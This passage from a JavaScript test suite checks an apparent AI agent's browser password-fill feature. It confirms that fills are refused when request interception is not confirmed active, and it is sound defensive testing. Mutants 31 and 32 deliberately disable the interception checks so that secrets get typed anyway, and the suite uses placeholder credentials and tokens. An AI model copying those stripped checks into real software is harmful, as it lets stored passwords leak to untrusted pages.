              const swapVerb = await post('/api/agent/browser/resolve', { handle: 'shop', argv: ['click', '#other'], wrapper: true, fillTicket: t1.fillTicket });
              const t2 = await post('/api/agent/browser/fill-vault', { prepare: true, handle: 'shop', target: '#pw', spec: 'shop.example.test#alice/password' });
              const swapTarget = await post('/api/agent/browser/resolve', { handle: 'shop', argv: ['fill', '#other', '--vault', 'shop.example.test#alice/password'], wrapper: true, fillTicket: t2.fillTicket });
              return {
                verbHasSocket: Boolean(swapVerb.socketDir && swapVerb.cdpUrl),
                targetHasSocket: Boolean(swapTarget.socketDir && swapTarget.cdpUrl),
              };
            } finally {
              srv.close();
              w.shutdown();
            }
          };
          const realBind = await runTicketProbe(RB, 'real');
          const mutBind = await runTicketProbe(RB_M29, 'mut');
          ok(realBind.verbHasSocket === true && realBind.targetHasSocket === true
            && mutBind.verbHasSocket === false && mutBind.targetHasSocket === false,
            'MUTANT 29 RED (r26 Minor 5 fillTicket-argv-binding): real consumeVaultFillTicket rejects verb/target-swapped argv (retains socketDir+cdpUrl); mutant returning true before argv check strips socketDir+cdpUrl',
            { realBind, mutBind });
        } else ok(false, 'MUTANT 29 RED (r26 Minor 5): anchor not found');
      }

      // ── r27 COMPULSORY 2: Fence Not Confirmed Active (`Fetch.enable` error / timeout, `Network.enable` error) => Refuse by Name (`login_fence_unavailable`), `0` `Input.insertText` + MUTANT 31 RED ──
      {
        const { WebSocketServer } = require(path.join(REPO, 'node_modules/ws'));
        const runFenceFailProbe = async (DialogsMod, faultKind, { viaRoute = false } = {}) => {
          let insertCalls = 0;
          let resolveCalls = 0;
          let firstFetchFaulted = false;
          let firstNetFaulted = false;
          let failNextRemodeFetch = false;
          let probeHolders = holdersM;
          let dmRef = null;
          const wssF = new WebSocketServer({ host: '127.0.0.1', port: 0 });
          await new Promise((r) => wssF.once('listening', r));
          const fPort = wssF.address().port;
          wssF.on('connection', (sock) => {
            sock.on('message', async (raw) => {
              const m = JSON.parse(String(raw));
              const send = (result) => sock.send(JSON.stringify({ id: m.id, ...(m.sessionId ? { sessionId: m.sessionId } : {}), result }));
              const sendErr = (code, message) => sock.send(JSON.stringify({ id: m.id, ...(m.sessionId ? { sessionId: m.sessionId } : {}), error: { code, message } }));
              if (m.method === 'Browser.getVersion') return send({ product: 'Chrome/154', userAgent: 'HeadlessChrome/154' });
              if (m.method === 'Target.setDiscoverTargets') {
                send({});
                sock.send(JSON.stringify({ method: 'Target.targetCreated', params: { targetInfo: { targetId: 'tab-f1', type: 'page', url: 'https://shop.example.test/login', title: 'Login' } } }));
                return;
              }
              if (m.method === 'Target.attachToTarget') return send({ sessionId: 'sid-f1' });
              if (m.method === 'Target.getTargets') return send({ targetInfos: [{ targetId: 'tab-f1', type: 'page', url: 'https://shop.example.test/login', title: 'Login' }] });
              if (m.method === 'Target.getTargetInfo') return send({ targetInfo: { targetId: 'tab-f1', type: 'page', url: 'https://shop.example.test/login' } });
              if (m.method === 'Page.getFrameTree') return send({ frameTree: { frame: { id: 'tab-f1', url: 'https://shop.example.test/login', securityOrigin: 'https://shop.example.test' }, childFrames: [] } });
              if (m.method === 'Page.createIsolatedWorld') return send({ executionContextId: 91 });
              if (m.method === 'Fetch.enable') {
                if (failNextRemodeFetch) {
                  failNextRemodeFetch = false;
                  return sendErr(-32000, 'Fetch dropped on remode before insert');
                }
                const pats = m.params?.patterns || [];
                const isFillFetch = pats.some((p) => p.requestStage === 'Response') || (pats.length === 1 && pats[0].urlPattern === '*' && !pats[0].resourceType);
                if (isFillFetch && !firstFetchFaulted) {
                  if (faultKind === 'fetch-error') {
                    firstFetchFaulted = true;
                    return sendErr(-32000, 'Fetch domain unavailable');
                  }
                  if (faultKind === 'fetch-timeout') {
                    firstFetchFaulted = true;
                    return; // never answer -> triggers interceptTimeoutMs
                  }
                }
                return send({});
              }
              if (m.method === 'Network.enable') {
                if (faultKind === 'net-error' && !firstNetFaulted) {
                  firstNetFaulted = true;
                  return sendErr(-32000, 'Network domain unavailable');
                }
                return send({});
              }
              if (m.method === 'Runtime.evaluate') {
                const expr = String(m.params?.expression || '');
                // B-33da (record 3093): the fill's WITNESS OF INPUT, set before the insert — a page that added its listeners answers true
                // (the r27 scenes' second fill, and the mutants' first, reach their insert only through it)
                if (expr.includes('window.vsFillWitness = w;')) return send({ result: { value: true } });
                if (expr.includes('isoOrigin')) {
                  return send({ result: { value: { ok: true, isoOrigin: 'https://shop.example.test', isoHref: 'https://shop.example.test/login' } } });
                }
                // `armAndPrepareTargetExpr` runs AFTER `preArmIntercept` confirmed the fence and BEFORE `guardBeforeInsert` + `resolveValue` + `Input.insertText`.
                if (faultKind === 'drop-before-insert' && !firstFetchFaulted && expr.includes('inert') && dmRef) {
                  firstFetchFaulted = true;
                  failNextRemodeFetch = true;
                  probeHolders = [{ browserKey: 'bk-human', sessionId: null, ephemeral: false, human: true, input: 'user' }];
                  await dmRef.arm('prof-fence', { by: 'person', budgetMs: 400 }); // flips w.mode -> 'person' -> syncTabFetchMode -> Fetch.enable fails -> e.fetchMode = null, e.credFetchAll = false
                }
                return send({ result: { value: { ok: true, verifiedEmpty: true } } });
              }
              if (m.method === 'Input.insertText') {
                insertCalls++;
                return send({});
              }
              return send({});
            });
          });

          const loginsStub = {
            precheckVaultFill: () => ({ ok: true, origin: 'https://shop.example.test', field: 'password', secret: true }),
            resolveFill: (opts) => {
              if (!opts.checkOnly) resolveCalls++;
              return {
                ok: true,
                checkOnly: !!opts.checkOnly,
                name: 'web-login:https://shop.example.test#alice',
                origin: 'https://shop.example.test',
                user: 'alice',
                field: 'password',
                slot: 'current',
                secret: true,
                value: opts.checkOnly ? undefined : 'FenceMustHold!9',
                rev: 1,
                entryGen: 'lg-abcdef012345',
                scrubSecrets: opts.checkOnly ? [] : ['FenceMustHold!9'],
                noteFillUse: () => ({ receipt: 'vr-fence1' }),
              };
            },
            isLocked: () => false,
          };
          const fenceProf = { id: 'prof-fence', label: 'FenceProfile' };
          const keeperStub = {
            ...skR24,
            profile: (id) => (id === 'prof-fence' ? fenceProf : null),
            profileByRef: (r) => (r === 'prof-fence' ? fenceProf : null),
            setFor: () => ({ attachments: [{ profileId: 'prof-fence', alias: 'prof-fence', label: 'FenceProfile', isDefault: true }], handles: ['prof-fence'] }),
            leasesFor: () => [{ profileId: 'prof-fence', browserKey: 'bk-mr24', sessionId: 'sid-fence-drop' }],
            inputStateFor: () => ({ input: 'agent', takenAt: 0 }),
            ephemeralFor: () => null,
            audit() {},
            noteLeaseUrl() {},
            onLease: () => () => {},
            cdpEndpointFor: async () => ({ ok: true, url: `ws://127.0.0.1:${fPort}` }),
            attach: async () => ({ ok: true, profileId: 'prof-fence', key: 'bk-mr24', mediated: true }),
          };
          const dm = withCurrentTab(DialogsMod).create({
            keeper: keeperStub,
            logins: loginsStub,
            holdersOf: () => probeHolders,
            leaseCountOf: () => 1,
            enableTimeoutMs: 400,
            interceptTimeoutMs: 80,
            log: quiet,
          });
          dmRef = dm;
          let routeSrv = null;
          try {
            await dm.arm('prof-fence');
            dm.noteActiveTab({ profileId: 'prof-fence', browserKey: 'bk-mr24' }, 'tab-f1');
            let first;
            let httpStatus = null;
            if (viaRoute) {
              const fSid = 'sid-fence-drop';
              const fTok = 'vsst_fencedrop123456';
              const fSessions = new Map([[fSid, { agentToken: fTok, _browserKey: 'bk-mr24', _browserVariant: 'D', name: 'Fence Agent', cwd: dirM10, backendSessionId: 'conv-fence' }]]);
              Rm.setup({ keeper: keeperStub, activeSessions: fSessions, dialogs: dm, logins: loginsStub, tasksForSession: () => [] });
              const fApp = express();
              fApp.use(express.json());
              fApp.use(Rm.router);
              routeSrv = await new Promise((resolve) => { const s = fApp.listen(0, '127.0.0.1', () => resolve(s)); });
              const rPort = routeSrv.address().port;
              const resp = await fetch(`http://127.0.0.1:${rPort}/api/agent/browser/fill-vault`, {
                method: 'POST',
                headers: { 'content-type': 'application/json', authorization: `Bearer ${fTok}` },
                body: JSON.stringify({ profile: 'prof-fence', target: '#pw', spec: 'shop.example.test#alice/password' }),
              });
              httpStatus = resp.status;
              first = await resp.json();
            } else {
              first = await dm.fillVaultField({ profileId: 'prof-fence', browserKey: 'bk-mr24' }, {
                target: '#pw',
                spec: 'shop.example.test#alice/password',
                targetId: 'tab-f1',
                facts: { conversationKeys: ['conv-fence'] },
              });
            }
            const firstInserts = insertCalls;
            const firstResolves = resolveCalls;
            const second = faultKind === 'fetch-error'
              ? await dm.fillVaultField({ profileId: 'prof-fence', browserKey: 'bk-mr24' }, {
                target: '#pw',
                spec: 'shop.example.test#alice/password',
                targetId: 'tab-f1',
                facts: { conversationKeys: ['conv-fence'] },
              })
              : null;
            return { first, httpStatus, firstInserts, firstResolves, second, totalInserts: insertCalls };
          } finally {
            if (routeSrv) await new Promise((r) => routeSrv.close(r));
            dm.shutdown();
            await new Promise((r) => wssF.close(r));
          }
        };

        const pFetchErr = await runFenceFailProbe(Dm, 'fetch-error');
        const pFetchTimeout = await runFenceFailProbe(Dm, 'fetch-timeout');
        const pNetErr = await runFenceFailProbe(Dm, 'net-error');
        const pDropBeforeInsert = await runFenceFailProbe(Dm, 'drop-before-insert', { viaRoute: true });
        ok(!pFetchErr.first.ok && pFetchErr.first.code === 'login_fence_unavailable'
          && /Fetch\.enable failed: Fetch domain unavailable/.test(String(pFetchErr.first.error || ''))
          && pFetchErr.firstInserts === 0 && pFetchErr.firstResolves === 0
          && Boolean(pFetchErr.second && pFetchErr.second.ok && pFetchErr.totalInserts === 1)
          && !pFetchTimeout.first.ok && pFetchTimeout.first.code === 'login_fence_unavailable'
          && /Fetch\.enable timed out/.test(String(pFetchTimeout.first.error || ''))
          && pFetchTimeout.firstInserts === 0 && pFetchTimeout.firstResolves === 0
          && !pNetErr.first.ok && pNetErr.first.code === 'login_fence_unavailable'
          && /Network\.enable failed/.test(String(pNetErr.first.error || ''))
          && pNetErr.firstInserts === 0 && pNetErr.firstResolves === 0
          && pDropBeforeInsert.httpStatus === 409 && !pDropBeforeInsert.first.ok && pDropBeforeInsert.first.code === 'login_fence_unavailable'
          && /interception dropped before typing/.test(String(pDropBeforeInsert.first.error || ''))
          && pDropBeforeInsert.firstInserts === 0 && pDropBeforeInsert.firstResolves === 0,
          'r27 Compulsory 2: Fetch.enable error, Fetch.enable timeout, Network.enable error, and fence drop after preArmIntercept before typing (HTTP 409) all refuse login_fence_unavailable with 0 Input.insertText calls and 0 secret resolves (and recover cleanly on the next fill)',
          { pFetchErr, pFetchTimeout, pNetErr, pDropBeforeInsert });

        // MUTANT 31 RED (r27 Compulsory 2 `fence-unconfirmed-allowed` at runActiveFill / preArmIntercept):
        const m31BdSrc = editAnchor(bdSrc,
          '    const fenceConfirmed = (fm, needCred = false) => Boolean(',
          '    const fenceConfirmed = (fm, needCred = false) => true || Boolean('
        , "src/server/browser-dialogs.js");
        if (m31BdSrc !== bdSrc) {
          const DM_M31 = MUT.load('src/server/browser-dialogs.js', m31BdSrc, 'r27-c2-fence-unconfirmed-allowed');
          const mFetchErr = await runFenceFailProbe(DM_M31, 'fetch-error');
          const mFetchTimeout = await runFenceFailProbe(DM_M31, 'fetch-timeout');
          ok(mFetchErr.first.ok === true && mFetchErr.firstInserts === 1
            && mFetchTimeout.first.ok === true && mFetchTimeout.firstInserts === 1,
            'MUTANT 31 RED (r27 Compulsory 2 fence-unconfirmed-allowed): stripping fenceConfirmed lets both Fetch.enable error and Fetch.enable timeout proceed to Input.insertText (insertCalls=1)',
            { mFetchErr, mFetchTimeout });
        } else ok(false, 'MUTANT 31 RED (r27 Compulsory 2): anchor not found');

        // MUTANT 32 RED (r27 Compulsory 2 3rd fence check inside `guardBeforeInsert` at `:3936`):
        // Keep `runActiveFill` (:3803) and `preArmIntercept` (:3922) intact, strip ONLY the `guardBeforeInsert` check!
        const m32BdSrc = editAnchor(bdSrc,
          "          if (!fenceConfirmed({ ok: true }, pre.field !== 'user')) {\n            return { ok: false, code: 'login_fence_unavailable', error: 'refused to fill because browser request interception dropped before typing — nothing was filled' };\n          }",
          '          /* MUTANT 32: 3rd fence check in guardBeforeInsert stripped */'
        , "src/server/browser-dialogs.js");
        if (m32BdSrc !== bdSrc) {
          const DM_M32 = MUT.load('src/server/browser-dialogs.js', m32BdSrc, 'r27-c2-guard-before-insert-fence-stripped');
          const mDrop = await runFenceFailProbe(DM_M32, 'drop-before-insert');
          ok(mDrop.first.ok === true && mDrop.firstInserts === 1 && mDrop.firstResolves === 1,
            'MUTANT 32 RED (r27 Compulsory 2 guardBeforeInsert-fence-stripped): stripping ONLY the 3rd fence check in guardBeforeInsert lets a post-preArm fence drop resolve the secret and call Input.insertText (insertCalls=1, resolveCalls=1)',
            mDrop);
        } else ok(false, 'MUTANT 32 RED (r27 Compulsory 2): anchor not found');
      }
    } finally {
      LF.clearAllFilledSecrets?.();
      LF_M15?.clearAllFilledSecrets?.();
      engR24.close();
      await fkR24.close();
      endAndRemove(dirM10);
    }
  }

  await runR28LoginNails({ repoDir: REPO, ok, MUT });
  const [r29Child, r30Child] = await Promise.all([r29ChildPromise, r30ChildPromise]);
  replayNailChild(r29Child, runR29LoginNails);
  replayNailChild(r30Child, runR30LoginNails);

  // lane chrome-157 (the round-32 take-over): 34 — round 32 deleted the legs that pinned «a restart and an unlock restore» with
  // their mutants (M19 among them); the floor follows the copies this suite still makes (on the builder's bytes too: 34 of 35)
  for (const r of copiesCensus(MUT.files, MUT.dir, REPO, { minCopies: 34 })) {
    ok(r.pass, 'mutant-copy census: ' + r.name, r.pass ? undefined : r.detail);
  }
}

console.log(fail ? `\nFAIL (${fail} failed, ${pass} passed)` : `\nALL PASS (${pass})`);
process.exit(fail ? 1 : 0);
